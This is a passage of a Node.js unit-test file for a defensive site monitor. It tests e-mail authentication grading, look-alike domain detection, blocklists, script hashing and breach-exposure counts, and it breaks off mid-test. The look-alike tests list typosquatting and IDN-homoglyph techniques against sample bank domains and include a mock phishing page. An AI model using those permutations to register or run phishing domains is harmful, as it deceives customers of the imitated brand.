/**
 * Castle Gate — six guard modules on top of the site monitor:
 *   1. e-mail authentication grading (SPF / DMARC / DKIM / MTA-STS / TLS-RPT) + weakening vs accepted state;
 *   2. look-alike / phishing domains (permutations, bounded DNS, CT names, known-lookalike baseline);
 *   3. blocklists on several URLs with several providers (URLhaus behind its own opt-in), blocklist-cleared;
 *   4. third-party script content hashes (hash_third_party_scripts, expected_rotation);
 *   5. breach exposure of authorized e-mail domains (counts only: no alias is ever kept);
 *   6. backup verification (exists, fresh, sha256, restore test with zip-slip / bomb guards) + CLI.
 *
 * Everything is local: injected DNS resolvers, injected provider transports, fixture files, HTTPS
 * servers on 127.0.0.1 with a throwaway CA made by the `openssl` CLI. Nothing reaches the internet.
 */

'use strict';

const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const https = require('node:https');
const crypto = require('node:crypto');
const { execFileSync } = require('node:child_process');

const monitor = require('../castle-gate/monitor');
const history = require('../castle-gate/monitor/history');
const dw = require('../castle-gate/monitor/domain-watch');
const emailAuth = require('../castle-gate/monitor/email-auth');
const look = require('../castle-gate/monitor/lookalikes');
const providers = require('../castle-gate/monitor/providers');
const breach = require('../castle-gate/monitor/breach-watch');
const backup = require('../castle-gate/monitor/backup-check');
const { normalizeConfig, blocklistUrls, TP_SCRIPT_MAX } = require('../castle-gate/monitor/site-observer');
const { evaluate, evaluateBlocklists, CONTROL_COVERED_BY } = require('../castle-gate/monitor/evaluator');
const { explainAlert, EXPLAIN } = require('../castle-gate/panel/explain');
const live = require('../castle-gate/evidence/live/live-site-probe');
const { generateKeyPair } = require('../castle-gate/crypto/signing-key');
const { signPayload } = require('../castle-gate/crypto/signer');
const { runCli } = require('../castle-gate/cli/bin');

const NO_OPENSSL = (() => { try { execFileSync('openssl', ['version'], { stdio: 'ignore' }); return false; } catch (e) { return 'openssl CLI not available'; } })();
const DAY = 86400000;
let WORK; let KEYS;
const servers = [];
const tmp = (p) => fs.mkdtempSync(path.join(WORK, p));
const types = (alerts) => alerts.map(a => `${a.type}:${a.severity}`);

before(() => { WORK = fs.mkdtempSync(path.join(os.tmpdir(), 'castle-guards-')); KEYS = generateKeyPair(); });
after(() => { for (const s of servers) { try { s.close(); } catch (e) { /* ignore */ } } fs.rmSync(WORK, { recursive: true, force: true }); });

async function quiet(fn) {
  const log = console.log; const err = console.error; const out = [];
  console.log = (...a) => out.push(a.join(' ')); console.error = (...a) => out.push(a.join(' '));
  try { return { code: await fn(), out: out.join('\n') }; } finally { console.log = log; console.error = err; }
}

const NEW_TYPES = ['email-auth-weakened', 'email-spf-weak', 'email-dmarc-weak', 'email-dkim-missing', 'email-transport-posture', 'email-null-mail-recommended', 'lookalike-domain', 'blocklist-cleared', 'third-party-script-changed', 'breach-exposure-new', 'backup-missing', 'backup-stale', 'backup-corrupt', 'backup-restore-failed'];

describe('guard modules: configuration, explanations, CQS mapping', () => {
  it('every network guard is OFF by default and strictly validated', () => {
    const c = normalizeConfig({});
    for (const k of ['check_urlhaus', 'hash_third_party_scripts', 'check_lookalikes', 'lookalike_fetch_pages', 'check_breaches']) assert.equal(c[k], false, k);
    assert.deepEqual(c.authorized_breach_domains, []);
    assert.deepEqual(c.lookalike_allowlist, []);
    assert.equal(c.lookalike_max_lookups, 60);
    assert.deepEqual(c.expected_rotation, {});
    assert.throws(() => normalizeConfig({ check_breaches: 'yes' }), /check_breaches must be true or false/);
    assert.throws(() => normalizeConfig({ authorized_breach_domains: ['not a domain'] }), /authorized_breach_domains/);
    assert.throws(() => normalizeConfig({ authorized_breach_domains: ['a.com', 'b.com', 'c.com', 'd.com', 'e.com', 'f.com'] }), /at most 5/);
    assert.throws(() => normalizeConfig({ lookalike_max_lookups: 0 }), /lookalike_max_lookups/);
    assert.throws(() => normalizeConfig({ expected_rotation: ['x'] }), /expected_rotation/);
    assert.deepEqual(normalizeConfig({ authorized_breach_domains: ['Cliente.COM.mx', 'cliente.com.mx'] }).authorized_breach_domains, ['cliente.com.mx']);
  });

  it('every new alert type has a plain-Spanish explanation (not the generic fallback)', () => {
    for (const t of NEW_TYPES) {
      assert.ok(EXPLAIN[t], `missing explanation for ${t}`);
      const e = explainAlert(t, 'HIGH');
      assert.ok(e.plain.length > 20 && /Nada se publica ni se cambia sin tu aprobación/.test(e.doing), t);
    }
  });

  it('no new type is forced onto a CQS control it does not explain', () => {
    const mapped = new Set(Object.values(CONTROL_COVERED_BY).flat());
    for (const t of NEW_TYPES) assert.ok(!mapped.has(t), t);
  });
});

// ------------------------------------------------------------------------------------------------
// 1. E-mail authentication
// ------------------------------------------------------------------------------------------------

const D = 'cliente.com.mx';
const BOOTSTRAP = { version: '1.0', publication: '2026-12-01T00:00:00Z', services: [[['mx'], ['https://rdap.mx/']]] };
function rdapDoc(now = Date.now()) {
  return {
    objectClassName: 'domain', ldhName: D, status: ['client transfer prohibited'], nameservers: [{ ldhName: 'ns1.dns.mx' }],
    secureDNS: { delegationSigned: false }, events: [{ eventAction: 'expiration', eventDate: new Date(now + 300 * DAY).toISOString() }],
    entities: [{ roles: ['registrar'], publicIds: [{ type: 'IANA Registrar ID', identifier: '1' }], vcardArray: ['vcard', [['fn', {}, 'text', 'Reg']]] }]
  };
}
function emailFixture({ spf = ['v=spf1 include:_spf.correo.mx -all'], dmarc = [`v=DMARC1; p=reject; rua=mailto:dmarc@${D}`], mx = [{ priority: 10, exchange: 'mx1.correo.mx.' }], dkim = 'v=DKIM1; k=rsa; p=MIIBIjANBgkq', sts = true, rpt = true, extraDns = {} } = {}) {
  const dns = { ...extraDns };
  if (mx) dns[`MX ${D}`] = mx;
  if (spf) dns[`TXT ${D}`] = spf.map(s => [s]).concat([['google-site-verification=x']]);
  if (dmarc) dns[`TXT _dmarc.${D}`] = dmarc.map(s => [s]);
  if (dkim) dns[`TXT s1._domainkey.${D}`] = [[dkim]];
  if (sts) dns[`TXT _mta-sts.${D}`] = [['v=STSv1; id=1']];
  if (rpt) dns[`TXT _smtp._tls.${D}`] = [[`v=TLSRPTv1; rua=mailto:tls@${D}`]];
  return { bootstrap: BOOTSTRAP, rdap: { [`https://rdap.mx/domain/${D}`]: rdapDoc() }, dns, mta_sts_policies: { [D]: 'version: STSv1\nmode: enforce\nmx: mx1.correo.mx\nmax_age: 604800\n' } };
}
const watch = (fix, prev = [], extra = {}) => dw.runDomainWatch({ provider: dw.fixtureProvider(fix), domain: D, dkimSelectors: ['s1'], previousEntries: prev, ...extra });
const asEntry = (obs) => ({ observation: { domain: obs } });

describe('1. e-mail authentication grading', () => {
  it('parsers: SPF qualifiers / lookup terms and DMARC tags', () => {
    const s = emailAuth.parseSpf('v=spf1 ip4:1.2.3.4 include:_spf.a.com a mx ~all');
    assert.equal(s.all, '~'); assert.equal(s.lookup_terms, 3); assert.deepEqual(s.includes, ['_spf.a.com']);
    const d = emailAuth.parseDmarc('v=DMARC1; p=quarantine; sp=none; pct=50; rua=mailto:x@y.z');
    assert.deepEqual(d, { p: 'quarantine', sp: 'none', pct: 50, rua: true, ruf: false });
  });

  it('a well-configured domain grades A and raises nothing', async () => {
    const r = await watch(emailFixture());
    assert.equal(r.observation.email.grade.grade, 'A');
    assert.equal(r.observation.email.grade.status, 'OBSERVED');
    assert.equal(r.observation.email.spf_analysis.count, 1);
    assert.deepEqual(r.alerts, []);
  });

  it('SPF: +all/?all HIGH, missing and multiple MEDIUM, ~all recorded as posture info only', async () => {
    const plus = await watch(emailFixture({ spf: ['v=spf1 include:_spf.correo.mx +all'] }));
    assert.ok(types(plus.alerts).includes('email-spf-weak:HIGH'), types(plus.alerts).join());
    const q = await watch(emailFixture({ spf: ['v=spf1 mx ?all'] }));
    assert.ok(types(q.alerts).includes('email-spf-weak:HIGH'));
    const none = await watch(emailFixture({ spf: null }));
    assert.ok(none.alerts.some(a => a.type === 'email-spf-weak' && a.severity === 'MEDIUM' && /No SPF/.test(a.title)));
    const multi = await watch(emailFixture({ spf: ['v=spf1 mx -all', 'v=spf1 a -all'] }));
    assert.ok(multi.alerts.some(a => a.type === 'email-spf-weak' && /permanent error/.test(a.title)));
    const soft = await watch(emailFixture({ spf: ['v=spf1 mx ~all'] }));
    assert.ok(!soft.alerts.some(a => a.type === 'email-spf-weak'), 'softfail is posture, not an alert');
    assert.ok(soft.observation.email.grade.findings.some(f => f.check === 'spf-softfail' && f.severity === 'INFO'));
  });

  it('SPF over 10 DNS lookups (RFC 7208 §4.6.4) => MEDIUM, counted recursively and bounded', async () => {
    const extraDns = {};
    const inc = [];
    for (let i = 0; i < 4; i++) { inc.push(`include:_s${i}.vendor.example`); extraDns[`TXT _s${i}.vendor.example`] = [[`v=spf1 a mx include:_n${i}.vendor.example -all`]]; extraDns[`TXT _n${i}.vendor.example`] = [['v=spf1 ip4:10.0.0.1 -all']]; }
    const r = await watch(emailFixture({ spf: [`v=spf1 ${inc.join(' ')} -all`], extraDns }));
    const a = r.alerts.find(x => x.type === 'email-spf-weak' && x.severity === 'MEDIUM');
    assert.ok(a && /DNS lookups/.test(a.title), types(r.alerts).join());
    assert.ok(r.observation.email.spf_analysis.count > 10);
    assert.ok(r.observation.email.spf_analysis.queries <= emailAuth.MAX_SPF_QUERIES);
    // Unbounded include loops stop at the query cap.
    const loop = { resolveTxt: async () => [['v=spf1 include:loop.example -all']] };
    const c = await emailAuth.countSpfLookups('v=spf1 include:loop.example -all', loop);
    assert.ok(c.queries <= emailAuth.MAX_SPF_QUERIES);
  });

  it('DMARC: missing HIGH, p=none MEDIUM, pct<100 and no rua LOW, weaker sp flagged', async () => {
    const miss = await watch(emailFixture({ dmarc: null }));
    assert.ok(types(miss.alerts).includes('email-dmarc-weak:HIGH'));
    const none = await watch(emailFixture({ dmarc: [`v=DMARC1; p=none; rua=mailto:d@${D}`] }));
    assert.ok(none.alerts.some(a => a.type === 'email-dmarc-weak' && a.severity === 'MEDIUM' && /p=none/.test(a.title)));
    const loose = await watch(emailFixture({ dmarc: ['v=DMARC1; p=reject; sp=none; pct=20'] }));
    const t = loose.alerts.filter(a => a.type === 'email-dmarc-weak').map(a => `${a.evidence.check}:${a.severity}`).sort();
    assert.deepEqual(t, ['dmarc-pct:LOW', 'dmarc-rua:LOW', 'dmarc-sp:MEDIUM']);
    assert.ok(!JSON.stringify(none.alerts).includes(`d@${D}`), 'report addresses are not copied into alerts');
  });

  it('DKIM: no selector configured => UNEXECUTED (never "missing"); configured but absent => MEDIUM', async () => {
    const r = await watch(emailFixture({ dkim: null }), [], { dkimSelectors: [] });
    assert.match(r.observation.email.grade.checks.dkim, /^UNEXECUTED/);
    assert.ok(!r.alerts.some(a => a.type === 'email-dkim-missing'));
    const m = await watch(emailFixture({ dkim: null }));
    assert.ok(types(m.alerts).includes('email-dkim-missing:MEDIUM'));
  });

  it('MTA-STS / TLS-RPT absent => LOW posture; a DNS error makes the check UNEXECUTED, not absent', async () => {
    const r = await watch(emailFixture({ sts: false, rpt: false }));
    const t = r.alerts.filter(a => a.type === 'email-transport-posture');
    assert.equal(t.length, 2); assert.ok(t.every(a => a.severity === 'LOW'));
    const g = emailAuth.gradeEmail({ status: 'PARTIAL', records: { MX: ['10 mx'], SPF: null, DMARC: null, DKIM: { s1: null }, MTA_STS: null, TLS_RPT: null } }, ['s1']);
    assert.deepEqual(g.findings, []);
    assert.equal(g.checks.spf, 'UNEXECUTED'); assert.equal(g.checks.dmarc, 'UNEXECUTED'); assert.match(g.checks.dkim, /^UNEXECUTED/);
    assert.equal(g.status, 'PARTIAL');
    assert.equal(emailAuth.gradeEmail({ status: 'UNEXECUTED' }).status, 'UNEXECUTED');
  });

  it('domain with no MX that sends nothing => one LOW null-mail recommendation, not a pile of HIGH alerts', async () => {
    const r = await watch(emailFixture({ mx: null, spf: null, dmarc: null, dkim: null, sts: false, rpt: false }), [], { dkimSelectors: [] });
    assert.deepEqual(types(r.alerts), ['email-null-mail-recommended:LOW']);
    assert.match(r.alerts[0].title, /v=spf1 -all/);
    const locked = await watch(emailFixture({ mx: null, spf: ['v=spf1 -all'], dmarc: ['v=DMARC1; p=reject;'], dkim: null, sts: false, rpt: false }), [], { dkimSelectors: [] });
    assert.deepEqual(locked.alerts, [], 'a correctly locked parked domain is quiet');
  });

  it('DMARC reject -> none vs the accepted state => email-auth-weakened HIGH until the operator accepts', async () => {
    const first = await watch(emailFixture());
    const weak = emailFixture({ dmarc: [`v=DMARC1; p=none; rua=mailto:d@${D}`], spf: ['v=spf1 include:_spf.correo.mx ~all'] });
    const r = await watch(weak, [asEntry(first.observation)]);
    const w = r.alerts.filter(a => a.type === 'email-auth-weakened');
    assert.deepEqual(w.map(a => `${a.evidence.record}:${a.evidence.before}->${a.evidence.now}:${a.severity}`).sort(), ['DMARC p:reject->none:HIGH', 'SPF:-all->~all:HIGH']);
    assert.equal(r.observation.accepted, false);
    const again = await watch(weak, [asEntry(first.observation), asEntry(r.observation)]);
    assert.ok(again.alerts.some(a => a.type === 'email-auth-weakened'), 'does not heal by itself');
    const ack = await watch(weak, [asEntry(first.observation)], { accept: true });
    const after = await watch(weak, [asEntry(first.observation), asEntry(ack.observation)]);
    assert.ok(!after.alerts.some(a => a.type === 'email-auth-weakened'));
  });
});

// ------------------------------------------------------------------------------------------------
// 2. Look-alike domains
// ------------------------------------------------------------------------------------------------

function fakeResolver(zones, { errorFor = new Set() } = {}) {
  const calls = [];
  const mk = (type) => async (name) => {
    calls.push(`${type} ${name}`);
    if (errorFor.has(name)) throw Object.assign(new Error('SERVFAIL'), { code: 'ESERVFAIL' });
    const z = zones[name];
    if (!z) throw Object.assign(new Error('nx'), { code: 'ENOTFOUND' });
    if (z[type] === undefined) throw Object.assign(new Error('nodata'), { code: 'ENODATA' });
    return z[type];
  };
  return { calls, resolveNs: mk('NS'), resolve4: mk('A'), resolve6: mk('AAAA'), resolveMx: mk('MX'), resolveTxt: mk('TXT') };
}

describe('2. look-alike / phishing domains', () => {
  it('permutations: every technique, capped at 300, punycode for IDN confusables, original excluded', () => {
    const c = look.generateLookalikes('cerrajeriamilan.com.mx');
    assert.equal(c.length, 300);
    const tech = new Set(c.map(x => x.technique));
    for (const t of ['omission', 'repetition', 'transposition', 'replacement', 'homoglyph', 'idn-homoglyph', 'hyphenation', 'tld-swap', 'keyword', 'bitsquatting']) assert.ok(tech.has(t), t);
    assert.ok(!c.some(x => x.domain === 'cerrajeriamilan.com.mx'));
    assert.ok(c.every(x => /^[a-z0-9.-]+$/.test(x.domain)), 'every candidate is ASCII (punycode)');
    const idn = c.find(x => x.technique === 'idn-homoglyph');
    assert.match(idn.domain, /^xn--/); assert.notEqual(idn.unicode, idn.domain);
    const small = look.generateLookalikes('banco.mx');
    for (const d of ['bnco.mx', 'bacno.mx', 'baanco.mx', 'b4nco.mx', 'banc0.mx', 'banco.com', 'banco-login.com', 'ban-co.mx']) assert.ok(small.some(x => x.domain === d), d);
    for (const k of ['q', 's', 'w', 'z']) assert.ok(look.adjacentKeys('a').includes(k), k);
    assert.ok(!look.adjacentKeys('a').includes('p'));
    assert.equal(look.generateLookalikes('banco.mx', { max: 10 }).length, 10);
    assert.throws(() => look.splitDomain('localhost'), /registrable/);
  });

  it('resolves within the lookup budget; MX => HIGH, A => MEDIUM, NS-only parked => recorded, not alerted', async () => {
    const zones = {
      'bnco.mx': { NS: ['ns.evil'], MX: [{ priority: 10, exchange: 'mail.bnco.mx.' }], A: ['203.0.113.7'] },
      'b4nco.mx': { NS: ['ns.evil'], A: ['203.0.113.8'] },
      'banco.com': { NS: ['ns.parking'] },
      'banco-login.com': { NS: ['ns.mine'], A: ['198.51.100.1'] }
    };
    const res = fakeResolver(zones);
    const r = await look.runLookalikes({ domain: 'banco.mx', resolver: res, maxLookups: 400, allowlist: ['banco-login.com'], previousEntries: [] });
    const o = r.observation;
    assert.equal(o.status, 'OBSERVED');
    assert.ok(o.lookups_used <= 400 && o.lookups_used === res.calls.length);
    assert.ok(!res.calls.some(c => c.endsWith('banco-login.com')), 'allowlisted defensive registration is never queried');
    const by = Object.fromEntries(r.alerts.map(a => [a.evidence.lookalike, a.severity]));
    assert.deepEqual(by, { 'bnco.mx': 'HIGH', 'b4nco.mx': 'MEDIUM' });
    assert.ok(o.alive.some(x => x.domain === 'banco.com' && x.ns && !x.a.length));
    // Known look-alikes do not alert again; gaining MX re-alerts.
    const again = await look.runLookalikes({ domain: 'banco.mx', resolver: fakeResolver(zones), maxLookups: 400, allowlist: ['banco-login.com'], previousEntries: [{ observation: { lookalikes: o } }] });
    assert.deepEqual(again.alerts, []);
    zones['b4nco.mx'].MX = [{ priority: 5, exchange: 'mx.b4nco.mx.' }];
    const gained = await look.runLookalikes({ domain: 'banco.mx', resolver: fakeResolver(zones), maxLookups: 400, allowlist: ['banco-login.com'], previousEntries: [{ observation: { lookalikes: again.observation } }] });
    assert.deepEqual(types(gained.alerts), ['lookalike-domain:HIGH']);
  });

  it('budget: a small lookup cap checks part of the list (PARTIAL) and the cursor continues next run', async () => {
    const res = fakeResolver({});
    const r1 = await look.runLookalikes({ domain: 'banco.mx', resolver: res, maxLookups: 20, previousEntries: [] });
    assert.equal(res.calls.length, 20);
    assert.equal(r1.observation.status, 'PARTIAL');
    assert.equal(r1.observation.cursor, 20);
    const res2 = fakeResolver({});
    const r2 = await look.runLookalikes({ domain: 'banco.mx', resolver: res2, maxLookups: 20, previousEntries: [{ observation: { lookalikes: r1.observation } }] });
    assert.equal(r2.observation.cursor, 40);
    assert.ok(!res2.calls.some(c => res.calls.includes(c)), 'next run checks new candidates');
  });

  it('fail closed: no resolver => UNEXECUTED; resolver errors => PARTIAL, never "no look-alikes"', async () => {
    const none = await look.runLookalikes({ domain: 'banco.mx', resolver: null, previousEntries: [] });
    assert.equal(none.observation.status, 'UNEXECUTED');
    const all = look.generateLookalikes('banco.mx').map(c => c.domain);
    const err = await look.runLookalikes({ domain: 'banco.mx', resolver: fakeResolver({}, { errorFor: new Set(all.slice(0, 3)) }), maxLookups: 400, previousEntries: [] });
    assert.equal(err.observation.status, 'PARTIAL');
    assert.equal(err.observation.errors.length, 3);
    const bad = await look.runLookalikes({ domain: 'localhost', resolver: fakeResolver({}), previousEntries: [] });
    assert.equal(bad.observation.status, 'UNEXECUTED');
  });

  it('CT names from the existing CT provider are checked first; a branded page makes it HIGH', async () => {
    const ctFile = path.join(tmp('ct-'), 'ct.json');
    fs.writeFileSync(ctFile, JSON.stringify([{ id: 1, issuer_name: 'CN=R3', name_value: 'banco-seguro-mx.net\nwww.banco-seguro-mx.net' }, { id: 2, issuer_name: 'CN=R3', name_value: 'banco.mx' }, { id: 3, issuer_name: 'CN=R3', name_value: 'unrelated.org' }]));
    const zones = { 'banco-seguro-mx.net': { NS: ['ns'], A: ['203.0.113.9'] } };
    const fetched = [];
    const r = await look.runLookalikes({ domain: 'banco.mx', resolver: fakeResolver(zones), maxLookups: 10, ctProvider: providers.fixtureCtProvider(ctFile), pageFetcher: async (h) => { fetched.push(h); return '<title>Banco - Inicia sesión</title>'; }, previousEntries: [] });
    assert.equal(r.observation.ct.status, 'OBSERVED');
    assert.equal(r.observation.ct.names, 1);
    const a = r.alerts.find(x => x.evidence.lookalike === 'banco-seguro-mx.net');
    assert.equal(a.severity, 'HIGH'); assert.equal(a.evidence.technique, 'ct-log'); assert.equal(a.evidence.brand_page, true);
    assert.deepEqual(fetched, ['banco-seguro-mx.net']);
  });
});

// ------------------------------------------------------------------------------------------------
// 3. Blocklists
// ------------------------------------------------------------------------------------------------

describe('3. blocklists: several URLs, several providers, per-provider status', () => {
  it('URLs: home + watched pages + apex and www of the public domain', () => {
    const ctx = { site: new URL('https://shop.cliente.com.mx/'), hostname: 'shop.cliente.com.mx' };
    assert.deepEqual(blocklistUrls(ctx, [{ url: 'https://shop.cliente.com.mx/pago' }]), ['https://shop.cliente.com.mx/', 'https://shop.cliente.com.mx/pago', 'https://cliente.com.mx/', 'https://www.cliente.com.mx/']);
    assert.deepEqual(blocklistUrls({ site: new URL('https://localhost:8443/'), hostname: 'localhost' }, []), ['https://localhost:8443/']);
  });

  it('URLhaus is behind its own opt-in; missing key or missing transport => that provider UNEXECUTED', async () => {
    assert.equal(providers.blocklistProviderSet({ env: {}, config: {} }).length, 1, 'URLhaus off by default');
    const set = providers.blocklistProviderSet({ env: {}, config: { check_urlhaus: true } });
    const r = await providers.runBlocklists(set, ['https://a.example/']);
    assert.equal(r.status, 'UNEXECUTED');
    assert.deepEqual(r.providers.map(p => `${p.name}:${p.status}`), ['google-web-risk|safe-browsing:UNEXECUTED', 'abuse.ch-urlhaus:UNEXECUTED']);
    assert.match(r.providers[1].reason, /CASTLE_GATE_URLHAUS_AUTH_KEY/);
    const noTransport = await providers.runBlocklists(providers.blocklistProviderSet({ env: { CASTLE_GATE_URLHAUS_AUTH_KEY: 'k-secret' }, config: { check_urlhaus: true } }), ['https://a.example/']);
    assert.match(noTransport.providers[1].reason, /not implemented yet/);
    assert.ok(!JSON.stringify(noTransport).includes('k-secret'), 'the key never reaches the observation');
  });

  it('aggregates matches across providers; PARTIAL when one provider could not run', async () => {
    const dir = tmp('bl-');
    const gFile = path.join(dir, 'g.json');
    fs.writeFileSync(gFile, JSON.stringify({ listed: [{ url: 'https://cliente.com.mx/', threat: 'SOCIAL_ENGINEERING' }] }));
    const uh = providers.fixtureUrlhausTransport({ listed: [{ url: 'https://cliente.com.mx/', threat: 'malware_download' }, { url: 'https://www.cliente.com.mx/', threat: 'malware_download' }] });
    const seen = [];
    const transport = async (u, o) => { seen.push(o.authKey); return uh(u); };
    const set = providers.blocklistProviderSet({ explicit: providers.fixtureBlocklistProvider(gFile), env: { CASTLE_GATE_URLHAUS_AUTH_KEY: 'abc' }, config: { check_urlhaus: true }, urlhausTransport: transport });
    const urls = ['https://cliente.com.mx/', 'https://www.cliente.com.mx/'];
    const r = await providers.runBlocklists(set, urls);
    assert.equal(r.status, 'OBSERVED');
    assert.equal(r.matches.length, 3);
    assert.deepEqual(seen, ['abc', 'abc'], 'Auth-Key comes from the environment');
    const cur = { blocklist: r }; const alerts = [];
    evaluateBlocklists({}, cur, (a) => alerts.push(a), null);
    const apex = alerts.find(a => a.subject === 'https://cliente.com.mx/');
    assert.equal(apex.severity, 'CRITICAL');
    assert.match(apex.title, /fixture:g\.json, abuse\.ch-urlhaus/);
    const partial = await providers.runBlocklists([set[0], { name: 'abuse.ch-urlhaus', provider: null, reason: 'CASTLE_GATE_URLHAUS_AUTH_KEY is not set' }], urls);
    assert.equal(partial.status, 'PARTIAL');
  });

  it('blocklist-cleared INFO when a listing disappears, only from a provider that ran and checked that URL', () => {
    const prev = { status: 'OBSERVED', provider: 'p1', urls: ['https://a.example/'], providers: [{ name: 'p1', status: 'OBSERVED' }], matches: [{ url: 'https://a.example/', threat: 'MALWARE', provider: 'p1' }] };
    const clean = { status: 'OBSERVED', provider: 'p1', urls: ['https://a.example/'], providers: [{ name: 'p1', status: 'OBSERVED' }], matches: [] };
    const out = []; evaluateBlocklists({}, { blocklist: clean }, (a) => out.push(a), prev);
    assert.deepEqual(out.map(a => `${a.type}:${a.severity}`), ['blocklist-cleared:INFO']);
    const down = { status: 'PARTIAL', provider: 'p2', urls: ['https://a.example/'], providers: [{ name: 'p1', status: 'UNEXECUTED' }, { name: 'p2', status: 'OBSERVED' }], matches: [] };
    const out2 = []; evaluateBlocklists({}, { blocklist: down }, (a) => out2.push(a), prev);
    assert.deepEqual(out2, [], 'an UNEXECUTED provider never clears a listing');
    const baselineListed = []; evaluateBlocklists({ blocklist: prev }, { blocklist: clean }, (a) => baselineListed.push(a), null);
    assert.equal(baselineListed.length, 1, 'the baseline counts as the previous state on the first run');
  });
});

// ------------------------------------------------------------------------------------------------
// 4. Third-party script content (pure evaluator)
// ------------------------------------------------------------------------------------------------

function tpObs({ sha = 'AAA', src = 'https://cdn.vendor.example/w.js', pages = ['/'], config = {}, sri = [] } = {}) {
  const cfg = normalizeConfig({ hash_third_party_scripts: true, ...config });
  const res = { url: src, kind: 'script', origin: new URL(src).origin, same_origin: false, pages, integrity: [], fetched: true, sha256: sha, sha384: `${sha}384`, bytes: 10, sri, cors_mode_ok: true };
  return {
    site_url: 'https://castle.example/', site_host: 'castle.example', observed_at: '2027-01-01T00:00:00.000Z', config: cfg,
    tls: { verified: { ok: true, authorized: true, chain: [] }, unverified: null }, cqs_controls: {}, pages: [], redirects: [], resources: [res],
    third_party_scripts: { status: 'OBSERVED', total: 1, hashed: 1, scripts: [{ src, origin: res.origin, pages, fetched: true, sha256: sha, sha384: `${sha}384`, bytes: 10, error: null }] },
    dns: null, ct: null, blocklist: null, coverage: {}, notes: []
  };
}

describe('4. third-party script content hashes (evaluator)', () => {
  it('changed content => HIGH; on a payment page => CRITICAL; expected_rotation => LOW; unchanged => nothing', () => {
    const t = (alerts) => alerts.filter(a => a.type === 'third-party-script-changed' || a.type === 'resource-content-changed').map(a => `${a.type}:${a.severity}`);
    assert.deepEqual(t(evaluate(tpObs(), tpObs())), []);
    assert.deepEqual(t(evaluate(tpObs(), tpObs({ sha: 'BBB' }))), ['third-party-script-changed:HIGH'], 'reported once, not also as resource-content-changed');
    const pay = { payment_paths: ['/pago'] };
    assert.deepEqual(t(evaluate(tpObs({ pages: ['/pago'], config: pay }), tpObs({ sha: 'BBB', pages: ['/pago'], config: pay }))), ['third-party-script-changed:CRITICAL']);
    const rot = { expected_rotation: { 'https://cdn.vendor.example': 'vendor ships a new build daily' } };
    const low = evaluate(tpObs({ config: rot }), tpObs({ sha: 'BBB', config: rot })).find(a => a.type === 'third-party-script-changed');
    assert.equal(low.severity, 'LOW'); assert.match(low.title, /expected rotation/);
    assert.deepEqual(t(evaluate(tpObs(), tpObs({ sha: 'BBB', sri: [{ valid_metadata: true, match: true, algorithm: 'sha384' }] }))), [], 'pinned by a matching SRI');
  });
});

// ------------------------------------------------------------------------------------------------
// 5. Breach exposure
// ------------------------------------------------------------------------------------------------

const ALIASES = ['juan.perez', 'ceo', 'ventas', 'admin'];
const HIBP_ANSWER = { 'juan.perez': ['Adobe', 'LinkedIn'], ceo: ['Adobe'], ventas: ['Canva', 'Adobe'], admin: ['evil@leak.example', 'LinkedIn'] };
const SECRET_STRINGS = ALIASES.concat(ALIASES.map(a => `${a}@${D}`), ['evil@leak.example', '@']);

function fakeHibp(answer, calls = []) {
  return async (url, headers) => {
    calls.push({ url, headers });
    if (url.includes('/breacheddomain/')) return answer === 404 ? { status: 404, json: null } : (typeof answer === 'number' ? { status: answer, json: null } : { status: 200, json: JSON.parse(JSON.stringify(answer)) });
    const name = decodeURIComponent(url.split('/breach/')[1]);
    return { status: 200, json: { Name: name, BreachDate: { Adobe: '2013-10-04', LinkedIn: '2012-05-05', Canva: '2019-05-24' }[name] || '2020-01-01' } };
  };
}
const bcfg = (extra = {}) => normalizeConfig({ check_breaches: true, authorized_breach_domains: [D], ...extra });

describe('5. breach exposure (counts only)', () => {
  it('HIBP domain-search answer => counts per breach; aliases and address-shaped names never survive', async () => {
    assert.deepEqual(breach.countsFromAliasMap(HIBP_ANSWER), [{ name: 'Adobe', count: 3 }, { name: 'Canva', count: 1 }, { name: 'LinkedIn', count: 2 }]);
    const calls = [];
    const p = breach.hibpProvider('key-123', { transport: fakeHibp(HIBP_ANSWER, calls) });
    const r = await p.domainSearch(D);
    assert.deepEqual(r.breaches, [{ name: 'Adobe', count: 3, date: '2013-10-04' }, { name: 'Canva', count: 1, date: '2019-05-24' }, { name: 'LinkedIn', count: 2, date: '2012-05-05' }]);
    assert.equal(calls[0].url, `https://haveibeenpwned.com/api/v3/breacheddomain/${D}`);
    assert.equal(calls[0].headers['hibp-api-key'], 'key-123');
    assert.ok(calls.slice(1).every(c => !c.headers['hibp-api-key']), 'the key is only sent to the domain search');
    assert.deepEqual((await breach.hibpProvider('k', { transport: fakeHibp(404) }).domainSearch(D)).breaches, []);
    await assert.rejects(breach.hibpProvider('key-123', { transport: fakeHibp(403) }).domainSearch(D), (e) => /HTTP 403/.test(e.message) && !e.message.includes('key-123'));
  });

  it('fail closed: flag off, no authorized domain, no key, provider error => UNEXECUTED; unlisted domain REFUSED', async () => {
    assert.equal((await breach.observeBreaches({ config: normalizeConfig({}) })).status, 'UNEXECUTED');
    assert.match((await breach.observeBreaches({ config: normalizeConfig({ check_breaches: true }) })).reason, /authorized_breach_domains/);
    const nokey = await breach.observeBreaches({ config: bcfg(), env: {} });
    assert.equal(nokey.status, 'UNEXECUTED'); assert.match(nokey.domains[0].reason, /CASTLE_GATE_HIBP_API_KEY/);
    const calls = [];
    const refused = await breach.observeBreaches({ config: bcfg(), domains: ['otro-cliente.com'], provider: breach.hibpProvider('k', { transport: fakeHibp(HIBP_ANSWER, calls) }) });
    assert.equal(refused.domains[0].status, 'REFUSED'); assert.equal(calls.length, 0, 'nothing is queried for an unlisted domain');
    const err = await breach.observeBreaches({ config: bcfg(), provider: breach.hibpProvider('k', { transport: fakeHibp(429) }) });
    assert.equal(err.status, 'UNEXECUTED'); assert.match(err.domains[0].reason, /rate limited/);
  });

  it('breach-exposure-new HIGH only for breaches not seen before; nothing private in observation, alerts or panel text', async () => {
    const provider = breach.hibpProvider('k', { transport: fakeHibp(HIBP_ANSWER) });
    const r1 = await breach.runBreachWatch({ config: bcfg(), provider, previousEntries: [] });
    assert.deepEqual(r1.alerts.map(a => `${a.type}:${a.severity}:${a.evidence.breach}:${a.evidence.accounts}`).sort(), ['breach-exposure-new:HIGH:Adobe:3', 'breach-exposure-new:HIGH:Canva:1', 'breach-exposure-new:HIGH:LinkedIn:2']);
    const prev = [{ observation: { breaches: r1.observation } }];
